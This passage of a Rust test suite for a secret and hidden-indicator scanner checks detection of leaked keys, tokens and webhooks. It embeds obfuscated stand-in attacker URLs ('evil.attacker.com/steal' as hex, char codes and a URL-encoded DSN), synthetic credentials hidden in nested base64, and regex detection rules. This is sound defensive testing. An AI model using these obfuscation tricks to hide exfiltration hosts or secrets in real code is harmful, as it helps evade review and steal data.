        assert!(types(&analyzer.analyze_content(trojan, "src/auth.js", "auth.js")).contains(&"Trojan Source"));
        let emoji = "const family = \"\u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}\";";
        assert!(analyzer.analyze_content(emoji, "src/emoji.js", "emoji.js").findings.is_empty());
        let bom = "\u{FEFF}using System;";
        assert!(analyzer.analyze_content(bom, "src/Program.cs", "Program.cs").findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_lockfiles_skipped() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = concat!("\"integrity\": \"sha512-k3J9xQ2m", "Z8vB7nL4pW6tR1yH5aB3cD4eF5gH6iJ7kL8mN9oP0qR1sT2uV3wX4yZ5==\"");
        assert!(analyzer.analyze_content(content, "package-lock.json", "package-lock.json").findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_detect_valid_hex_url() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let hex_url = "687474703a2f2f6576696c2e61747461636b65722e636f6d2f7374656164";
        let content = format!("var payload = '{}';", hex_url);
        let result = analyzer.analyze_content(&content, "src/loader.js", "loader.js");
        assert!(types(&result).contains(&"Hidden IOC (Hex)"));
        Ok(())
    }

    #[test]
    fn test_odd_hex_skipped() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = "var payload = '687474703a2f2f6576696c2e61747461636b65722e636f6d2f payload';";
        let result = analyzer.analyze_content(content, "src/loader.js", "loader.js");
        assert!(!types(&result).contains(&"Hidden IOC (Hex)"));
        Ok(())
    }

    #[test]
    fn test_detect_url_encoded_connstr() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = concat!("dsn = postgres%3A%2F%2Fadmin%3AXk9m", "P2vL8qR4%40evil.attacker.com%3A5432%2Fdb");
        let result = analyzer.analyze_content(content, "src/config.py", "config.py");
        assert!(types(&result).contains(&"Hidden IOC (URL Encoded)"));
        assert!(result.findings.iter().all(|f| !f.description.contains("Xk9m")));
        Ok(())
    }

    #[test]
    fn test_detect_char_array_url() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = "var c = [104,116,116,112,58,47,47,101,118,105,108,46,97,116,116,97,99,107,101,114,46,99,111,109];";
        let result = analyzer.analyze_content(content, "src/obf.js", "obf.js");
        assert!(types(&result).contains(&"Hidden IOC (Char Array)"));
        Ok(())
    }

    #[test]
    fn test_char_array_with_secret() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let char_codes: String = concat!("AKIA", "Z7QM4KXV2HJD5NPR")
            .bytes()
            .map(|b| b.to_string())
            .collect::<Vec<_>>()
            .join(",");
        let content = format!("var k = [{}];", char_codes);
        let result = analyzer.analyze_content(&content, "src/steal.js", "steal.js");
        assert_eq!(types(&result), vec!["AWS Key"]);
        assert!(result.findings[0].description.contains("char array"));
        assert_eq!(result.findings[0].match_content, concat!("AKIA", "Z7QM4KXV2HJD5NPR"));
        Ok(())
    }

    fn pseudo_random_bytes(seed: u64, count: usize) -> Vec<u8> {
        let mut state = seed;
        (0..count)
            .map(|_| {
                state ^= state << 13;
                state ^= state >> 7;
                state ^= state << 17;
                (state >> 24) as u8
            })
            .collect()
    }

    fn hex_value(seed: u64, bytes: usize) -> String {
        pseudo_random_bytes(seed, bytes).iter().map(|b| format!("{:02x}", b)).collect()
    }

    fn b64_value(seed: u64, bytes: usize) -> String {
        general_purpose::STANDARD.encode(pseudo_random_bytes(seed, bytes))
    }

    fn production_rules_analyzer() -> Result<SecretAnalyzer, AnalyzerError> {
        let rules = vec![
            ("GitHub Token".to_string(), r"\bghp_[a-zA-Z0-9]{36}\b".to_string()),
            (
                "Generic API Key".to_string(),
                r#"(?i)\b[a-z0-9_.-]*?(?:key|secret|token)["']?\s*(?:=>|:=|[:=])\s*["'][0-9a-zA-Z\-_/+=]{16,256}["']"#.to_string(),
            ),
            (
                "Token in URL".to_string(),
                r"(?i)[?&](?:access_token|auth_token|api_token|private_token|token|auth|api_key|apikey|key|secret|client_secret|password|passwd|pwd)=[0-9A-Za-z\-_.~%+/]{16,256}".to_string(),
            ),
            (
                "Slack Incoming Webhook".to_string(),
                r"https://hooks\.slack\.com/services/T[A-Z0-9]{8,12}/B[A-Z0-9]{8,12}/[a-zA-Z0-9]{24}".to_string(),
            ),
        ];
        SecretAnalyzer::new(rules, Vec::new())
    }

    #[test]
    fn test_generic_secret_names_in_code_and_config() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let key = hex_value(7, 32);
        let java = format!("class Crypto {{\n  static final String KEY = \"{}\";\n}}\n", key);
        let found = analyzer.analyze_content(&java, "src/main/java/app/Crypto.java", "Crypto.java");
        assert_eq!(types(&found), vec!["Generic API Key"]);
        assert!(found.findings[0].confidence >= 0.6);
        let workflow = format!("env:\n  CHALLENGE_79_KEY: \"{}\"\n", key);
        let found = analyzer.analyze_content(&workflow, ".github/workflows/ci.yml", "ci.yml");
        assert_eq!(types(&found), vec!["Generic API Key"]);
        let json = format!("{{\"key\":\"{}\",\"secret\":\"{}\"}}", b64_value(11, 12), b64_value(13, 32));
        let found = analyzer.analyze_content(&json, "src/main/resources/service.json", "service.json");
        assert!(found.findings.iter().any(|f| f.finding_type == "Generic API Key" && f.confidence >= 0.6));
        let constant = format!("public static final String newKey = \"{}\";", b64_value(17, 32));
        let found = analyzer.analyze_content(&constant, "src/main/java/app/Keys.java", "Keys.java");
        assert_eq!(types(&found), vec!["Generic API Key"]);
        Ok(())
    }

    #[test]
    fn test_generic_secret_names_skip_non_secrets() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let noisy = format!(
            "public_key = \"{}\"\ncache_key = \"{}\"\n{{\"NextToken\": \"{}\"}}\nmonkey = \"{}\"\nstripe_key = \"pk_live_{}\"\n",
            b64_value(19, 30),
            hex_value(23, 32),
            b64_value(29, 30),
            b64_value(31, 30),
            hex_value(37, 12),
        );
        assert!(analyzer.analyze_content(&noisy, "src/settings.py", "settings.py").findings.is_empty());
        let comment = format!("# api_key = \"{}\"\nFROM debian:12\n", b64_value(41, 30));
        assert!(analyzer.analyze_content(&comment, "Dockerfile.web", "Dockerfile.web").findings.is_empty());
        let token = github_token("Zx81kQm2Lp0aRtY7vWn3Hc5Jd9Fg6B");
        let github = analyzer.analyze_content(&format!("GITHUB_TOKEN = \"{}\"", token), "src/ci.py", "ci.py");
        assert_eq!(types(&github), vec!["GitHub Token"]);
        let invalid = analyzer.analyze_content(
            concat!("GITHUB_TOKEN = \"ghp_", "ABCDEFGHIJKLMNOPQRSTUVWXYZ012345abcd\""),
            "src/ci.py",
            "ci.py",
        );
        assert!(invalid.findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_token_in_url_query() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let line = format!(
            "{{\"manage\": \"https://alerts.acme-corp.net/manage?token={}&auth={}\"}}",
            concat!("y0al6ghk2qt9", "wxm4bn7rp3cv5"),
            hex_value(43, 16),
        );
        let found = analyzer.analyze_content(&line, "src/main/java/app/Canary.java", "Canary.java");
        assert_eq!(types(&found), vec!["Token in URL", "Token in URL"]);
        let benign = "next = \"https://api.acme-corp.net/items?page_token=Q2FsbGVkU29tZXRoaW5nTG9uZw&token=${TOKEN}\"";
        assert!(analyzer.analyze_content(benign, "src/client.py", "client.py").findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_secret_hidden_in_nested_base64() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let webhook = |secret: &str| {
            format!(concat!("https://hooks.slack", ".com/services/T0AB3CD7EF/B0GH4IJ9KL/{}"), secret)
        };
        let twice = |value: &str| general_purpose::STANDARD.encode(general_purpose::STANDARD.encode(value));
        let real = format!("ARG hook_url=\"{}\"\n", twice(&webhook("q8Rz2LmW7vNc4KpX9tYb3HsJ")));
        let found = analyzer.analyze_content(&real, "Dockerfile.web", "Dockerfile.web");
        assert_eq!(types(&found), vec!["Slack Incoming Webhook"]);
        assert!(found.findings[0].description.contains("Base64"));
        assert!(found.findings[0].confidence >= 0.85);
        let properties = format!("CHALLENGE_SLACK_WEBHOOK_URL={}\n", twice(&webhook("q8Rz2LmW7vNc4KpX9tYb3HsJ")));
        let found = analyzer.analyze_content(&properties, "src/main/resources/application.properties", "application.properties");
        assert_eq!(types(&found), vec!["Slack Incoming Webhook"]);
        let exported = format!("export HOOK={}\n", twice(&webhook("q8Rz2LmW7vNc4KpX9tYb3HsJ")));
        assert_eq!(types(&analyzer.analyze_content(&exported, "deploy/env.sh", "env.sh")), vec!["Slack Incoming Webhook"]);
        let placeholder = format!("ARG hook_url=\"{}\"\n", twice(&webhook(&"X".repeat(24))));
        assert!(analyzer.analyze_content(&placeholder, "Dockerfile", "Dockerfile").findings.is_empty());
        Ok(())
    }

    fn pem(label: &str, body: &str) -> String {
        format!("-----BEGIN {label}-----\n{body}\n-----END {label}-----\n")
    }

    #[test]
    fn test_openssh_and_compact_private_keys() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let mut openssh: Vec<u8> = b"openssh-key-v1\0".to_vec();
        for field in [&b"none"[..], &b"none"[..], &b""[..]] {
            openssh.extend((field.len() as u32).to_be_bytes());
            openssh.extend(field);
        }
        openssh.extend(1u32.to_be_bytes());
        openssh.extend(51u32.to_be_bytes());
        openssh.extend(11u32.to_be_bytes());
        openssh.extend(b"ssh-ed25519");
        openssh.extend(32u32.to_be_bytes());
        openssh.extend(pseudo_random_bytes(41, 200));
        let body = general_purpose::STANDARD.encode(&openssh);
        let lines: Vec<&str> = body.as_bytes().chunks(70).filter_map(|c| std::str::from_utf8(c).ok()).collect();
        let label = concat!("OPENSSH ", "PRIVATE KEY");
        let found = analyzer.analyze_content(&pem(label, &lines.join("\n")), ".ssh/deploy.keys", "deploy.keys");
        assert_eq!(types(&found), vec!["Private Key"]);
        let mut compact = vec![0x30, 0x2e, 0x02, 0x01, 0x00, 0x30, 0x05, 0x06, 0x03, 0x2b, 0x65, 0x70, 0x04, 0x22, 0x04, 0x20];
        compact.extend(pseudo_random_bytes(43, 32));
        let label = concat!("PRIVATE ", "KEY");
        let found = analyzer.analyze_content(&pem(label, &general_purpose::STANDARD.encode(&compact)), "deploy/ed25519.pem", "ed25519.pem");
        assert_eq!(types(&found), vec!["Private Key"]);
        compact.truncate(30);
        let found = analyzer.analyze_content(&pem(label, &general_purpose::STANDARD.encode(&compact)), "deploy/ed25519.pem", "ed25519.pem");
        assert!(found.findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_token_in_url_inside_block_comment() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let content = format!("class A {{}}\n/*\n{{\"manage_url\": \"http://hooks.internal.net/manage?auth={}\"}}\n*/\n", hex_value(52, 16));
        let found = analyzer.analyze_content(&content, "src/main/java/A.java", "A.java");
        assert_eq!(types(&found), vec!["Token in URL"]);
        let docs = "/*\n * Call https://api.service.net/v1/items?access_token=YOUR_ACCESS_TOKEN_HERE\n */\n";
        assert!(analyzer.analyze_content(docs, "src/main/java/B.java", "B.java").findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_private_key_hidden_in_base64() -> Result<(), AnalyzerError> {
        let analyzer = production_rules_analyzer()?;
        let body: String = (0..20)
            .map(|i| format!("MIIEow{:02}IBAAKCAQEA3x8Kq9Lm2Np4Rs6Tu8Vw0Xy2Za4Bc6De8Fg0Hi2Jk4Lm6No8\n", i))
            .collect();
        let pem = format!(concat!("-----BEGIN RSA ", "PRIVATE KEY-----\n{}-----END RSA PRIVATE KEY-----\n"), body);
        let manifest = format!("data:\n  tls.key: {}\n", general_purpose::STANDARD.encode(pem));
        let found = analyzer.analyze_content(&manifest, "k8s/main.key", "main.key");
        assert_eq!(types(&found), vec!["Private Key"]);
        assert_eq!(found.findings[0].line, 2);
        assert!(found.findings[0].description.contains("Base64"));
        Ok(())
    }
}
